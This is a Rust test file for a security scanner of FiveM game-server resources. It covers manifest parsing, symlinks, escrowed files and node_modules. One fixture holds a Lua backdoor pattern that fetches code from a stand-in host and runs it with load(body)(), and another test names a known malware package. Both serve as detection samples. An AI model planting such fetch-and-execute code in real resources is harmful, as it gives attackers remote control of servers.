use std::io;
use std::path::{Path, PathBuf};

use engine::{Report, Resource, UNANALYZABLE, scan};

fn scanner(path: &str) -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../fixtures/scanner").join(path)
}

fn fixture() -> Report {
    scan(&scanner("")).unwrap()
}

fn names(report: &Report) -> Vec<&str> {
    report.resources.iter().map(|r| r.name.as_str()).collect()
}

fn resource<'a>(report: &'a Report, name: &str) -> &'a Resource {
    report.resources.iter().find(|r| r.name == name).unwrap()
}

fn files(r: &Resource) -> Vec<(&str, bool, bool, bool)> {
    r.files.iter().map(|f| (f.path.as_str(), f.server, f.client, f.encrypted)).collect()
}

fn unanalyzable(report: &Report) -> Vec<(&str, &str)> {
    let mut list: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.rule == UNANALYZABLE)
        .map(|f| (f.resource.as_str(), f.file.as_str()))
        .collect();
    list.sort();
    list
}

#[test]
fn finds_resources_like_fxserver() {
    assert_eq!(names(&fixture()), ["badmanifest", "both", "escrowed", "legacy", "modules", "shop"]);
}

#[test]
fn scans_a_resource_or_a_folder_of_resources() {
    let single = scan(&scanner("resources/[core]/shop")).unwrap();
    assert_eq!(names(&single), ["shop"]);
    let folder = scan(&scanner("resources")).unwrap();
    assert_eq!(names(&folder), names(&fixture()));
    let nested = scan(&scanner("download")).unwrap();
    assert_eq!(names(&nested), ["one"]);
    let repo = scan(&scanner("repo")).unwrap();
    assert_eq!(names(&repo), ["police"]);
    for report in [&single, &folder, &nested, &repo] {
        let cfg: Vec<_> = report.findings.iter().filter(|f| f.file == "server.cfg").map(|f| (f.rule, f.resource.as_str(), f.detail.as_str())).collect();
        assert_eq!(cfg, [(UNANALYZABLE, "", "cfg.no_server")]);
    }
    assert!(!unanalyzable(&fixture()).contains(&("", "server.cfg")));
}

#[test]
fn reads_sides_and_globs_from_the_manifest() {
    let report = fixture();
    let shop = resource(&report, "shop");
    assert_eq!(
        files(shop),
        [
            ("broken.lua", true, false, false),
            ("client/hash.lua", false, true, false),
            ("client/main.lua", false, true, false),
            ("html/index.html", false, true, false),
            ("server/main.lua", true, false, false),
            ("shared/config.lua", true, true, false),
        ]
    );
    assert_eq!(shop.refs, ["@es_extended/imports.lua", "@oxmysql/lib/MySQL.lua"]);
    assert!(!shop.escrow);
    assert_eq!(files(resource(&report, "legacy")), [("main.lua", true, false, false)]);
    assert_eq!(files(resource(&report, "both")), [("a.lua", false, true, false)]);
}

#[test]
fn a_required_file_runs_where_the_file_that_requires_it_runs() {
    let report = fixture();
    assert_eq!(
        files(resource(&report, "modules")),
        [
            ("client/main.lua", false, true, false),
            ("init.lua", true, true, false),
            ("server/bank.lua", true, false, false),
            ("server/main.lua", true, false, false),
            ("shared/items.lua", true, true, false),
        ]
    );
}

#[test]
fn escrow_files_are_listed_not_read() {
    let report = fixture();
    let escrowed = resource(&report, "escrowed");
    assert!(escrowed.escrow);
    assert_eq!(
        files(escrowed),
        [
            ("client.js", false, true, true),
            ("client.lua", false, true, true),
            ("config.lua", true, true, false),
            ("html/app.js", false, true, false),
            ("html/index.html", false, true, false),
        ]
    );
    assert!(!unanalyzable(&report).iter().any(|(r, _)| *r == "escrowed"));
}

#[test]
fn unparsable_files_become_info_findings() {
    let report = fixture();
    assert_eq!(
        unanalyzable(&report),
        [
            ("badmanifest", "fxmanifest.lua"),
            ("shop", "broken.lua"),
            // A lone backtick: full_moon errors or panics (#359), either way the scan goes on.
            ("shop", "client/hash.lua"),
        ]
    );
    assert!(resource(&report, "badmanifest").files.is_empty());
}

#[test]
fn rejects_a_folder_without_resources() {
    assert_eq!(scan(&scanner("resources/[core]/shop/client")).unwrap_err().kind(), io::ErrorKind::NotFound);
}

#[cfg(windows)]
#[test]
fn follows_links_and_survives_unreadable_folders() {
    use std::fs;
    use std::process::Command;

    let run = |tool: &str, args: &[&Path]| Command::new("cmd").arg("/c").arg(tool).args(args).status().unwrap().success();
    let root = Path::new(env!("CARGO_TARGET_TMPDIR")).join("links");
    let resources = root.join("resources");
    let locked = resources.join("[locked]");
    let unlock = || run("icacls", &[&locked, Path::new("/remove:d"), Path::new("*S-1-1-0")]);
    if locked.exists() {
        unlock();
    }
    let _ = fs::remove_dir_all(&root);

    let target = root.join("target_res");
    fs::create_dir_all(&target).unwrap();
    fs::create_dir_all(locked.join("hidden")).unwrap();
    fs::write(root.join("server.cfg"), "").unwrap();
    fs::write(target.join("fxmanifest.lua"), "client_scripts { '**/x.lua' }").unwrap();
    fs::write(target.join("x.lua"), "print('linked')").unwrap();
    fs::write(locked.join("hidden").join("fxmanifest.lua"), "").unwrap();
    assert!(run("mklink", &[Path::new("/J"), &resources.join("linked"), &target]));
    assert!(run("mklink", &[Path::new("/J"), &target.join("loop"), &target]));
    assert!(run("icacls", &[&locked, Path::new("/deny"), Path::new("*S-1-1-0:(RX)")]));

    let report = scan(&root);
    unlock();
    let report = report.unwrap();
    let names: Vec<&str> = report.resources.iter().map(|r| r.name.as_str()).collect();
    assert_eq!(names, ["linked"]);
    assert_eq!(files(&report.resources[0]), [("x.lua", false, true, false)]);
    assert_eq!(unanalyzable(&report), [("[locked]", "")]);
}

#[test]
fn reads_node_modules_only_when_listed() {
    use std::fs;

    let root = Path::new(env!("CARGO_TARGET_TMPDIR")).join("node_modules_test");
    let code = "PerformHttpRequest('https://example.invalid/x', function(_, body) load(body)() end);;\n";
    let hits = |manifest: &str| -> Vec<String> {
        fs::write(root.join("fxmanifest.lua"), manifest).unwrap();
        let report = scan(&root).unwrap();
        report.findings.iter().filter(|f| f.file != "server.cfg").map(|f| format!("{} {}:{}", f.rule, f.file, f.line)).collect()
    };
    fs::create_dir_all(root.join("node_modules/tool")).unwrap();
    fs::write(root.join("node_modules/tool/run.lua"), code).unwrap();
    fs::write(root.join("server.lua"), code).unwrap();
    assert_eq!(hits("server_script 'server.lua'"), ["SEC-04 server.lua:1"]);
    assert_eq!(hits("server_scripts { 'server.lua', 'node_modules/tool/run.lua' }"), ["SEC-04 node_modules/tool/run.lua:1", "SEC-04 server.lua:1"]);
}

#[test]
fn finds_the_malware_package_in_node_modules() {
    let root = std::env::temp_dir().join(format!("five_security-npm-{}", std::process::id()));
    for package in ["fivem-monitor", "left-pad"] {
        let dir = root.join("node_modules").join(package);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("package.json"), format!("{{ \"name\": \"{package}\" }}")).unwrap();
    }
    std::fs::write(root.join("fxmanifest.lua"), "fx_version 'cerulean'\n").unwrap();
    let report = scan(&root);
    std::fs::remove_dir_all(&root).unwrap();
    let report = report.unwrap();
    assert_eq!(report.resources[0].unlisted.iter().map(|f| f.path.as_str()).collect::<Vec<_>>(), ["node_modules/fivem-monitor/package.json"]);
    assert!(report.findings.iter().any(|f| f.detail == "sec04.known"));
}
